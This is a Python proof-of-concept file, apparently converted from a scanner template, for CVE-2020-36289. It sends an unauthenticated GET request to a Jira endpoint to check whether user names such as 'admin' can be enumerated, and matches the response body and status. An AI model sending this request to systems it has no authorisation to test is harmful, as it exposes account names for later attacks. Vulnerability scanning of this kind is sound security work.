# -*- coding: utf-8 -*-
# POC: Jira Unauth User Enumeration (CVE-2020-36289)  [severity: low]
# 源文件: 51 - T16.yml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': 'Jira-Unauth-User-Enumeration-CVE-2020-36289',
 'info': {'name': 'Jira Unauth User Enumeration (CVE-2020-36289)',
          'author': 'hacktifycs',
          'severity': 'low',
          'description': 'An adversary can perform a Un-Auth User Enumeration',
          'reference': 'unknown',
          'tags': 'jira'},
 'requests': [{'raw': ['GET /secure/QueryComponentRendererValue!Default.jspa?assignee=user:admin '
                       'HTTP/1.1\n'
                       'Host: \n'
                       'User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:87.0) '
                       'Gecko/20100101 Firefox/87.0\n'
                       'Accept: '
                       'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8\n'
                       'Accept-Language: '
                       'zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2\n'
                       'Accept-Encoding: gzip, deflate\n'
                       'Connection: close\n'
                       'Upgrade-Insecure-Requests: 1\n'
                       '\n'],
               'matchers-condition': 'and',
               'matchers': [{'type': 'regex', 'regex': ['user:admin'], 'part': 'body'},
                            {'type': 'status', 'status': [200]}]}]}
